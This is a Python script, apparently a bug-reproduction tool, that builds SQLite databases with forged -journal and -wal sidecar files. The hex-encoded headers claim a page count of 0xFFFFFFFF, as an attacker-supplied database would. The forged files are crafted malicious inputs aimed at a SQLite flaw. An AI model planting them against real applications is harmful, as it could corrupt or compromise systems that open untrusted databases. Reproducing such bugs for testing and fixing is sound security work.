#!/usr/bin/env python3
"""mk_vac_variants.py CLI353 OUTDIR

Build the two sidecar variants of SQLite test misc007.sql (bug 17 of
anthropic-20261216, commit 029446353f) as an attacker-supplied app database
would have them (DB + forged *-journal / *-wal in the same directory):

  OUTDIR/hj.db  + OUTDIR/hj.db-journal  (512 bytes, db size = 0xFFFFFFFF pages)
  OUTDIR/hj2.db + OUTDIR/hj2.db-wal     (568 bytes: WAL header + 1 frame, page 2,
                                         commit field = 0xFFFFFFFF pages)
"""
import os
import subprocess
import sys

MK = """PRAGMA page_size=512;
PRAGMA auto_vacuum=0;
CREATE TABLE u(a); CREATE TABLE p(b); CREATE TABLE t(b);
INSERT INTO u VALUES(1);
WITH RECURSIVE s(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM s WHERE i<10)
  INSERT INTO p SELECT 'p' || hex(zeroblob(50)) FROM s;
WITH RECURSIVE s(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM s WHERE i<140)
  INSERT INTO t SELECT 't' || hex(zeroblob(50)) FROM s;
"""
JOURNAL = bytes.fromhex("d9d505f920a163d7" "00000000" "00000000" "ffffffff"
                        "00000200" "00000200") + bytes(484)
WAL = (bytes.fromhex("377f0683002de21800000200000000001111111122222222"
                     "2715dbe8f010d7c3"
                     "00000002ffffffff1111111122222222cf2b5d040343e228"
                     "0d0000000101fc0001fc")
       + bytes(498) + bytes.fromhex("02010209"))


def clean(db):
    for suf in ("", "-journal", "-wal", "-shm"):
        try:
            os.remove(db + suf)
        except FileNotFoundError:
            pass


def main():
    cli, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    hj = os.path.join(out, "hj.db")
    clean(hj)
    subprocess.run([cli, hj], input=MK.encode(), check=True)
    open(hj + "-journal", "wb").write(JOURNAL)

    hw = os.path.join(out, "hj2.db")
    clean(hw)
    subprocess.run([cli, hw], input=MK.encode(), check=True)
    subprocess.run([cli, hw, "PRAGMA journal_mode=wal;"], check=True,
                   stdout=subprocess.DEVNULL)
    # The CLI checkpoints and deletes the empty -wal on close; the DB header
    # stays in WAL mode.  Write the forged -wal (568 bytes) next to it.
    for suf in ("-wal", "-shm"):
        try:
            os.remove(hw + suf)
        except FileNotFoundError:
            pass
    open(hw + "-wal", "wb").write(WAL)
    print(hj)
    print(hw)


if __name__ == "__main__":
    main()
